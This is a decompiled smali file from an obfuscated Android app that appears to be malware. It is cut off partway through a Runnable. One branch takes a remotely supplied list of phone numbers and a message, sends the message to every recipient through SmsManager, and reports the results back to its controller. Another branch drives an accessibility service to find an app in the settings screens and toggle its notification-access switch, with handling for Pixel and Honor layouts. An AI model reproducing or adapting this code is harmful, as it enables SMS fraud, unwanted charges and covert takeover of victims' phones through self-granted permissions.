.class public final synthetic Le;
.super Ljava/lang/Object;
.source "SourceFile"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic a:I

.field public final synthetic b:Landroid/app/Service;

.field public final synthetic c:Ljava/io/Serializable;


# direct methods
.method public synthetic constructor <init>(Landroid/app/Service;Ljava/io/Serializable;I)V
    .registers 4

    .line 1
    iput p3, p0, Le;->a:I

    iput-object p1, p0, Le;->b:Landroid/app/Service;

    iput-object p2, p0, Le;->c:Ljava/io/Serializable;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 25

    move-object/from16 v1, p0

    iget v0, v1, Le;->a:I

    const-string v4, "LinearLayout"

    const/4 v6, 0x5

    const-string v7, "PermissionNodeHandler"

    const-wide/16 v8, 0x12c

    const-string v11, "/3)..."

    const-string v12, "AutoPermissionService"

    iget-object v15, v1, Le;->c:Ljava/io/Serializable;

    iget-object v5, v1, Le;->b:Landroid/app/Service;

    packed-switch v0, :pswitch_data_5a2

    check-cast v5, Lvdc/xf/ml/Fjm;

    check-cast v15, [B

    sget-object v0, Lvdc/xf/ml/Fjm;->voy:Lvdc/xf/ml/Fjm;

    invoke-virtual {v5}, Ljava/lang/Object;->getClass()Ljava/lang/Class;

    .line 1
    const-string v2, "ConnectionService"

    :try_start_21
    new-instance v0, Ljava/io/ByteArrayInputStream;

    invoke-direct {v0, v15}, Ljava/io/ByteArrayInputStream;-><init>([B)V

    .line 2
    new-instance v3, Ljava/io/DataInputStream;

    invoke-direct {v3, v0}, Ljava/io/DataInputStream;-><init>(Ljava/io/InputStream;)V

    .line 3
    invoke-static {v3}, Lo0;->e(Ljava/io/DataInputStream;)J

    move-result-wide v6

    .line 4
    new-instance v4, Ljava/util/ArrayList;

    invoke-direct {v4}, Ljava/util/ArrayList;-><init>()V

    const-wide/16 v8, 0x0

    :goto_36
    cmp-long v0, v8, v6

    if-gez v0, :cond_48

    .line 5
    invoke-static {v3}, Lo0;->f(Ljava/io/DataInputStream;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v4, v0}, Ljava/util/ArrayList;->add(Ljava/lang/Object;)Z

    const-wide/16 v10, 0x1

    add-long/2addr v8, v10

    goto :goto_36

    :catch_45
    move-exception v0

    goto/16 :goto_144

    .line 6
    :cond_48
    invoke-static {v3}, Lo0;->f(Ljava/io/DataInputStream;)Ljava/lang/String;

    move-result-object v9

    .line 7
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v3, "\ud83d\udce8 Bulk SMS: "

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/util/ArrayList;->size()I

    move-result v3

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v3, " recipients, msg length="

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v9}, Ljava/lang/String;->length()I

    move-result v3

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v2, v0}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 8
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x1f

    if-lt v0, v3, :cond_80

    .line 9
    const-class v0, Landroid/telephony/SmsManager;

    invoke-virtual {v5, v0}, Landroid/content/Context;->getSystemService(Ljava/lang/Class;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/telephony/SmsManager;

    :goto_7e
    move-object v15, v0

    goto :goto_85

    .line 10
    :cond_80
    invoke-static {}, Landroid/telephony/SmsManager;->getDefault()Landroid/telephony/SmsManager;

    move-result-object v0

    goto :goto_7e

    :goto_85
    if-eqz v15, :cond_13c

    .line 11
    new-instance v3, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v3}, Ljava/io/ByteArrayOutputStream;-><init>()V

    .line 12
    invoke-virtual {v4}, Ljava/util/ArrayList;->size()I

    move-result v0

    int-to-long v6, v0

    invoke-static {v6, v7}, Lo0;->i(J)[B

    move-result-object v0

    invoke-virtual {v3, v0}, Ljava/io/OutputStream;->write([B)V

    .line 13
    invoke-virtual {v4}, Ljava/util/ArrayList;->size()I

    move-result v12

    const/4 v0, 0x0

    :goto_9d
    if-ge v0, v12, :cond_132

    invoke-virtual {v4, v0}, Ljava/util/ArrayList;->get(I)Ljava/lang/Object;

    move-result-object v6

    add-int/lit8 v21, v0, 0x1

    move-object/from16 v16, v6

    check-cast v16, Ljava/lang/String;

    .line 14
    const-string v0, ""
    :try_end_ab
    .catch Ljava/lang/Exception; {:try_start_21 .. :try_end_ab} :catch_45

    .line 15
    :try_start_ab
    invoke-virtual {v9}, Ljava/lang/String;->length()I

    move-result v6

    const/16 v7, 0xa0

    if-le v6, v7, :cond_c8

    .line 16
    invoke-virtual {v15, v9}, Landroid/telephony/SmsManager;->divideMessage(Ljava/lang/String;)Ljava/util/ArrayList;

    move-result-object v18

    const/16 v19, 0x0

    const/16 v20, 0x0

    const/16 v17, 0x0

    .line 17
    invoke-virtual/range {v15 .. v20}, Landroid/telephony/SmsManager;->sendMultipartTextMessage(Ljava/lang/String;Ljava/lang/String;Ljava/util/ArrayList;Ljava/util/ArrayList;Ljava/util/ArrayList;)V
    :try_end_c0
    .catch Ljava/lang/Exception; {:try_start_ab .. :try_end_c0} :catch_c3

    move-object/from16 v7, v16

    goto :goto_d1

    :catch_c3
    move-exception v0

    move-object/from16 v7, v16

    :goto_c6
    const/4 v6, 0x0

    goto :goto_ed

    :cond_c8
    const/4 v10, 0x0

    const/4 v11, 0x0

    const/4 v8, 0x0

    move-object v6, v15

    move-object/from16 v7, v16

    .line 18
    :try_start_ce
    invoke-virtual/range {v6 .. v11}, Landroid/telephony/SmsManager;->sendTextMessage(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/app/PendingIntent;Landroid/app/PendingIntent;)V
    :try_end_d1
    .catch Ljava/lang/Exception; {:try_start_ce .. :try_end_d1} :catch_ea

    .line 19
    :goto_d1
    :try_start_d1
    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    const-string v8, "\ud83d\udce8 Bulk SMS sent to "

    invoke-virtual {v6, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v6

    invoke-static {v2, v6}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I
    :try_end_e5
    .catch Ljava/lang/Exception; {:try_start_d1 .. :try_end_e5} :catch_e7

    const/4 v6, 0x1

    goto :goto_118

    :catch_e7
    move-exception v0

    const/4 v6, 0x1

    goto :goto_ed

    :catch_ea
    move-exception v0

    move-object v15, v6

    goto :goto_c6

    .line 20
    :goto_ed
    :try_start_ed
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    move-result-object v8

    if-eqz v8, :cond_f8

    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    move-result-object v0

    goto :goto_fc

    :cond_f8
    invoke-virtual {v0}, Ljava/lang/Object;->toString()Ljava/lang/String;

    move-result-object v0

    .line 21
    :goto_fc
    new-instance v8, Ljava/lang/StringBuilder;

    invoke-direct {v8}, Ljava/lang/StringBuilder;-><init>()V

    const-string v10, "\ud83d\udce8 Bulk SMS failed to "

    invoke-virtual {v8, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v10, ": "

    invoke-virtual {v8, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v8

    invoke-static {v2, v8}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;)I

    .line 22
    :goto_118
    invoke-static {v7}, Lo0;->j(Ljava/lang/String;)[B

    move-result-object v7

    invoke-virtual {v3, v7}, Ljava/io/OutputStream;->write([B)V

    .line 23
    invoke-virtual {v3, v6}, Ljava/io/ByteArrayOutputStream;->write(I)V

    .line 24
    invoke-static {v0}, Lo0;->j(Ljava/lang/String;)[B

    move-result-object v0

    invoke-virtual {v3, v0}, Ljava/io/OutputStream;->write([B)V
    :try_end_129
    .catch Ljava/lang/Exception; {:try_start_ed .. :try_end_129} :catch_45

    const-wide/16 v6, 0x64

    .line 25
    :try_start_12b
    invoke-static {v6, v7}, Ljava/lang/Thread;->sleep(J)V
    :try_end_12e
    .catch Ljava/lang/InterruptedException; {:try_start_12b .. :try_end_12e} :catch_12e
    .catch Ljava/lang/Exception; {:try_start_12b .. :try_end_12e} :catch_45

    :catch_12e
    move/from16 v0, v21

    goto/16 :goto_9d

    .line 26
    :cond_132
    :try_start_132
    invoke-virtual {v3}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object v0

    const/16 v3, 0x59

    invoke-virtual {v5, v3, v0}, Lvdc/xf/ml/Fjm;->λwiпf(B[B)V

    goto :goto_153

    .line 27
    :cond_13c
    new-instance v0, Ljava/lang/IllegalStateException;

    const-string v3, "SmsManager is null"

    invoke-direct {v0, v3}, Ljava/lang/IllegalStateException;-><init>(Ljava/lang/String;)V

    throw v0
    :try_end_144
    .catch Ljava/lang/Exception; {:try_start_132 .. :try_end_144} :catch_45

    .line 28
    :goto_144
    const-string v3, "Error handling bulk SMS send"

    invoke-static {v2, v3, v0}, La0;->b(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)V

    .line 29
    new-instance v3, Ljava/lang/StringBuilder;

    const-string v4, "Error handling bulk SMS send: "

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 30
    invoke-static {v0, v3, v2}, Ls0;->a(Ljava/lang/Exception;Ljava/lang/StringBuilder;Ljava/lang/String;)V

    :goto_153
    return-void

    :pswitch_154
    check-cast v5, Lvdc/xf/ml/H;

    check-cast v15, Ljava/lang/String;

    .line 31
    iget-object v0, v5, Lvdc/xf/ml/H;->ЛΓФκr:Landroid/os/Handler;

    const/16 v17, 0x1

    iget-boolean v14, v5, Lvdc/xf/ml/H;->ΚМ:Z

    if-nez v14, :cond_162

    goto/16 :goto_3d8

    .line 32
    :cond_162
    invoke-virtual {v5}, Lvdc/xf/ml/H;->Иje()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v14

    const/16 v2, 0x12

    if-nez v14, :cond_179

    .line 33
    const-string v3, "\ud83d\udd14 Root is null, retrying..."

    invoke-static {v12, v3}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 34
    new-instance v3, Ld;

    invoke-direct {v3, v5, v2}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    invoke-virtual {v0, v3, v8, v9}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto/16 :goto_3d8

    .line 35
    :cond_179
    iget-object v3, v5, Lvdc/xf/ml/H;->кiвы:Ln0;

    if-eqz v3, :cond_180

    .line 36
    invoke-virtual {v3, v14}, Ln0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 37
    :cond_180
    new-instance v3, Ljava/lang/StringBuilder;

    const-string v8, "\ud83d\udd14 Handling notification access for app: "

    invoke-direct {v3, v8}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v15}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-static {v7, v3}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    if-eqz v15, :cond_325

    .line 38
    invoke-virtual {v15}, Ljava/lang/String;->isEmpty()Z

    move-result v3

    if-eqz v3, :cond_19b

    goto/16 :goto_325

    .line 39
    :cond_19b
    invoke-virtual {v14, v15}, Landroid/view/accessibility/AccessibilityNodeInfo;->findAccessibilityNodeInfosByText(Ljava/lang/String;)Ljava/util/List;

    move-result-object v3

    if-eqz v3, :cond_1a7

    .line 40
    invoke-interface {v3}, Ljava/util/List;->isEmpty()Z

    move-result v8

    if-eqz v8, :cond_1b4

    .line 41
    :cond_1a7
    const-string v3, "\ud83d\udd14 Method: findByText failed, trying recursive case-insensitive search..."

    invoke-static {v7, v3}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 42
    new-instance v3, Ljava/util/ArrayList;

    invoke-direct {v3}, Ljava/util/ArrayList;-><init>()V

    .line 43
    invoke-static {v14, v15, v3}, Lo0;->m(Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/util/ArrayList;)V

    .line 44
    :cond_1b4
    invoke-interface {v3}, Ljava/util/List;->isEmpty()Z

    move-result v8

    if-eqz v8, :cond_1c6

    .line 45
    const-string v3, "\ud83d\udd14 \u26a0\ufe0f App name not found: "

    invoke-virtual {v3, v15}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    invoke-static {v7, v3}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    :cond_1c3
    :goto_1c3
    const/4 v13, 0x0

    goto/16 :goto_32c

    .line 46
    :cond_1c6
    new-instance v8, Ljava/lang/StringBuilder;

    const-string v9, "\ud83d\udd14 Found app name nodes: "

    invoke-direct {v8, v9}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-interface {v3}, Ljava/util/List;->size()I

    move-result v9

    invoke-virtual {v8, v9}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v8

    invoke-static {v7, v8}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 47
    const-string v8, "\ud83d\udd14 Trying Method 1: Clickable parent (Pixel/Stock)"

    invoke-static {v7, v8}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 48
    invoke-interface {v3}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v8

    :goto_1e4
    invoke-interface {v8}, Ljava/util/Iterator;->hasNext()Z

    move-result v9

    if-eqz v9, :cond_255

    invoke-interface {v8}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v9

    check-cast v9, Landroid/view/accessibility/AccessibilityNodeInfo;

    move-object v10, v9

    const/4 v2, 0x0

    :goto_1f2
    if-ge v2, v6, :cond_24f

    if-eqz v10, :cond_24f

    .line 49
    invoke-virtual {v10}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    move-result v22

    if-eqz v22, :cond_23f

    .line 50
    new-instance v6, Ljava/lang/StringBuilder;

    const-string v13, "\ud83d\udd14 Found clickable container: "

    invoke-direct {v6, v13}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v10}, Landroid/view/accessibility/AccessibilityNodeInfo;->getClassName()Ljava/lang/CharSequence;

    move-result-object v13

    invoke-virtual {v6, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v6

    invoke-static {v7, v6}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 51
    invoke-static {v10}, Lo0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    move-result v6

    if-eq v10, v9, :cond_21a

    .line 52
    invoke-virtual {v10}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 53
    :cond_21a
    invoke-interface {v3}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v13

    :goto_21e
    invoke-interface {v13}, Ljava/util/Iterator;->hasNext()Z

    move-result v23

    if-eqz v23, :cond_234

    invoke-interface {v13}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v23

    move-object/from16 v1, v23

    check-cast v1, Landroid/view/accessibility/AccessibilityNodeInfo;

    if-eq v1, v9, :cond_231

    invoke-virtual {v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    :cond_231
    move-object/from16 v1, p0

    goto :goto_21e

    :cond_234
    if-eqz v6, :cond_23f

    .line 54
    const-string v1, "\ud83d\udd14 \u2705 Clicked on app to open details"

    invoke-static {v7, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    :goto_23b
    move/from16 v13, v17

    goto/16 :goto_32c

    .line 55
    :cond_23f
    invoke-virtual {v10}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v1

    if-eq v10, v9, :cond_248

    .line 56
    invoke-virtual {v10}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    :cond_248
    add-int/lit8 v2, v2, 0x1

    move-object v10, v1

    const/4 v6, 0x5

    move-object/from16 v1, p0

    goto :goto_1f2

    :cond_24f
    move-object/from16 v1, p0

    const/16 v2, 0x12

    const/4 v6, 0x5

    goto :goto_1e4

    .line 57
    :cond_255
    const-string v1, "\ud83d\udd14 Trying Method 2: Honor-style row + switch toggle"

    invoke-static {v7, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 58
    invoke-interface {v3}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v1

    :cond_25e
    :goto_25e
    invoke-interface {v1}, Ljava/util/Iterator;->hasNext()Z

    move-result v2

    if-eqz v2, :cond_30c

    invoke-interface {v1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v2

    check-cast v2, Landroid/view/accessibility/AccessibilityNodeInfo;

    move-object v8, v2

    const/4 v6, 0x0

    const/4 v9, 0x0

    :goto_26d
    const/16 v10, 0x8

    if-ge v6, v10, :cond_2a4

    if-eqz v8, :cond_2a4

    .line 59
    invoke-virtual {v8}, Landroid/view/accessibility/AccessibilityNodeInfo;->getClassName()Ljava/lang/CharSequence;

    move-result-object v10

    if-eqz v10, :cond_297

    .line 60
    invoke-interface {v10}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v10

    .line 61
    const-string v13, "RecyclerView"

    invoke-virtual {v10, v13}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v13

    if-eqz v13, :cond_286

    goto :goto_2a4

    .line 62
    :cond_286
    invoke-virtual {v10, v4}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v10

    if-eqz v10, :cond_297

    if-eqz v9, :cond_293

    if-eq v9, v2, :cond_293

    .line 63
    invoke-virtual {v9}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 64
    :cond_293
    invoke-static {v8}, Landroid/view/accessibility/AccessibilityNodeInfo;->obtain(Landroid/view/accessibility/AccessibilityNodeInfo;)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v9

    .line 65
    :cond_297
    invoke-virtual {v8}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v10

    if-eq v8, v2, :cond_2a0

    .line 66
    invoke-virtual {v8}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    :cond_2a0
    add-int/lit8 v6, v6, 0x1

    move-object v8, v10

    goto :goto_26d

    :cond_2a4
    :goto_2a4
    if-nez v9, :cond_2a7

    goto :goto_25e

    .line 67
    :cond_2a7
    new-instance v6, Ljava/lang/StringBuilder;

    const-string v8, "\ud83d\udd14 Honor: row container found: "

    invoke-direct {v6, v8}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v9}, Landroid/view/accessibility/AccessibilityNodeInfo;->getClassName()Ljava/lang/CharSequence;

    move-result-object v8

    invoke-virtual {v6, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v6

    invoke-static {v7, v6}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 68
    sget-object v6, Lo0;->c:[Ljava/lang/String;

    invoke-static {v9, v6}, Lo0;->l(Landroid/view/accessibility/AccessibilityNodeInfo;[Ljava/lang/String;)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v6

    if-nez v6, :cond_2c8

    .line 69
    invoke-static {v9}, Lo0;->n(Landroid/view/accessibility/AccessibilityNodeInfo;)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v6

    :cond_2c8
    if-eqz v6, :cond_305

    .line 70
    const-string v1, "\ud83d\udd14 Honor: found switch widget, attempting to toggle..."

    invoke-static {v7, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 71
    invoke-static {v6}, Lo0;->d(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    move-result v1

    if-eq v6, v9, :cond_2da

    if-eq v6, v2, :cond_2da

    .line 72
    invoke-virtual {v6}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    :cond_2da
    if-eq v9, v2, :cond_2df

    .line 73
    invoke-virtual {v9}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 74
    :cond_2df
    invoke-interface {v3}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v3

    :cond_2e3
    :goto_2e3
    invoke-interface {v3}, Ljava/util/Iterator;->hasNext()Z

    move-result v4

    if-eqz v4, :cond_2f5

    invoke-interface {v3}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v4

    check-cast v4, Landroid/view/accessibility/AccessibilityNodeInfo;

    if-eq v4, v2, :cond_2e3

    invoke-virtual {v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    goto :goto_2e3

    :cond_2f5
    if-eqz v1, :cond_2fe

    .line 75
    const-string v1, "\ud83d\udd14 \u2705 Honor: toggled notification switch for app"

    invoke-static {v7, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    goto/16 :goto_23b

    .line 76
    :cond_2fe
    const-string v1, "\ud83d\udd14 \u274c Honor: failed to toggle switch for app"

    invoke-static {v7, v1}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    goto/16 :goto_1c3

    :cond_305
    if-eq v9, v2, :cond_25e

    .line 77
    invoke-virtual {v9}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    goto/16 :goto_25e

    .line 78
    :cond_30c
    const-string v1, "\ud83d\udd14 \u274c Clickable container / switch not found"

    invoke-static {v7, v1}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 79
    invoke-interface {v3}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v1

    :goto_315
    invoke-interface {v1}, Ljava/util/Iterator;->hasNext()Z

    move-result v2

    if-eqz v2, :cond_1c3

    invoke-interface {v1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v2

    check-cast v2, Landroid/view/accessibility/AccessibilityNodeInfo;

    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    goto :goto_315

    .line 80
    :cond_325
    :goto_325
    const-string v1, "\ud83d\udd14 \u26a0\ufe0f App name is null or empty"

    invoke-static {v7, v1}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    goto/16 :goto_1c3

    .line 81
    :goto_32c
    invoke-virtual {v14}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    const-wide/16 v1, 0x320

    if-eqz v13, :cond_34b

    .line 82
    const-string v3, "\ud83d\udd14 \u2705 Notification access handled via NODES!"

    invoke-static {v12, v3}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    const/4 v3, 0x0

    .line 83
    iput-boolean v3, v5, Lvdc/xf/ml/H;->ΚМ:Z

    .line 84
    iput v3, v5, Lvdc/xf/ml/H;->Πpл:I

    .line 85
    iput v3, v5, Lvdc/xf/ml/H;->xγps:I

    .line 86
    new-instance v3, Ld;

    const/16 v4, 0x1a

    invoke-direct {v3, v5, v15, v4}, Ld;-><init>(Lvdc/xf/ml/H;Ljava/lang/String;I)V

    invoke-virtual {v0, v3, v1, v2}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto/16 :goto_3d8

    .line 87
    :cond_34b
    iget v3, v5, Lvdc/xf/ml/H;->xγps:I

    const/4 v4, 0x3

    if-ge v3, v4, :cond_39a

    .line 88
    new-instance v3, Ljava/lang/StringBuilder;

    const-string v4, "\ud83d\udd14 App not found in visible list, scrolling down ("

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget v4, v5, Lvdc/xf/ml/H;->xγps:I

    add-int/lit8 v4, v4, 0x1

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v3, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-static {v12, v3}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 89
    invoke-virtual {v5}, Lvdc/xf/ml/H;->Иje()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v3

    if-nez v3, :cond_370

    :goto_36e
    const/4 v6, 0x0

    goto :goto_387

    .line 90
    :cond_370
    invoke-static {v3}, Lvdc/xf/ml/H;->пk(Landroid/view/accessibility/AccessibilityNodeInfo;)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v4

    if-eqz v4, :cond_383

    const/16 v6, 0x1000

    .line 91
    invoke-virtual {v4, v6}, Landroid/view/accessibility/AccessibilityNodeInfo;->performAction(I)Z

    move-result v6

    .line 92
    invoke-virtual {v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 93
    invoke-virtual {v3}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    goto :goto_387

    .line 94
    :cond_383
    invoke-virtual {v3}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    goto :goto_36e

    :goto_387
    if-eqz v6, :cond_39a

    .line 95
    iget v3, v5, Lvdc/xf/ml/H;->xγps:I

    add-int/lit8 v3, v3, 0x1

    iput v3, v5, Lvdc/xf/ml/H;->xγps:I

    .line 96
    new-instance v3, Ld;

    const/16 v4, 0x12

    invoke-direct {v3, v5, v4}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    invoke-virtual {v0, v3, v1, v2}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto :goto_3d8

    .line 97
    :cond_39a
    iget v1, v5, Lvdc/xf/ml/H;->Πpл:I

    add-int/lit8 v1, v1, 0x1

    iput v1, v5, Lvdc/xf/ml/H;->Πpл:I

    const/4 v4, 0x3

    if-lt v1, v4, :cond_3b6

    .line 98
    const-string v0, "\ud83d\udd14 \u274c Failed to handle notification access after 3 attempts/scrolls, skipping..."

    invoke-static {v12, v0}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;)I

    const/4 v3, 0x0

    .line 99
    iput-boolean v3, v5, Lvdc/xf/ml/H;->ΚМ:Z

    .line 100
    iput v3, v5, Lvdc/xf/ml/H;->Πpл:I

    .line 101
    iput v3, v5, Lvdc/xf/ml/H;->xγps:I

    .line 102
    invoke-virtual {v5}, Lvdc/xf/ml/H;->ЛΞnκ()V

    .line 103
    invoke-virtual {v5}, Lvdc/xf/ml/H;->bg()V

    goto :goto_3d8

    .line 104
    :cond_3b6
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udd14 \u274c Failed to handle via nodes, retrying ("

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget v2, v5, Lvdc/xf/ml/H;->Πpл:I

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v12, v1}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 105
    new-instance v1, Ld;

    const/16 v4, 0x12

    invoke-direct {v1, v5, v4}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    const-wide/16 v2, 0x1f4

    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    :goto_3d8
    return-void

    :pswitch_3d9
    const/16 v17, 0x1

    .line 106
    check-cast v5, Lvdc/xf/ml/H;

